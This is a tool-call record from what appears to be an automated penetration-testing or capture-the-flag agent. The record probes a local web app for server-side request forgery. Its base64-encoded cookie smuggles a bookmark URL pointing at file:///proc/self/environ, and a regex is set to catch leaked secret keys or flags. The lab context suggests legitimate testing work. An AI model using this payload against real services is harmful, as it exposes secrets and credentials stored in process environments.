# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若回显含SECRET_KEY/FLAG即SSRF成立并记录；若无环境变量内容则转http://回环变体","directly_call_identifier":"ssrf_environ_cookie_list_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: bookmarks=W3sibmFtZSI6ICJwd24iLCAidXJsIjogImZpbGU6Ly8vcHJvYy9zZWxmL2Vudmlyb24ifV0=; user=c5d5831d22424551a7a0ccd378939311\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36","https":"auto","method":"GET","redirect-times":0,"regexp-match":"(?i)secret|key|flag|environ|pwn|error|exception","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32864/list"},"next_movements":[{"id":"ssrf_with_bookmarks_cookie","op":"doing"}],"server_name":""}
```

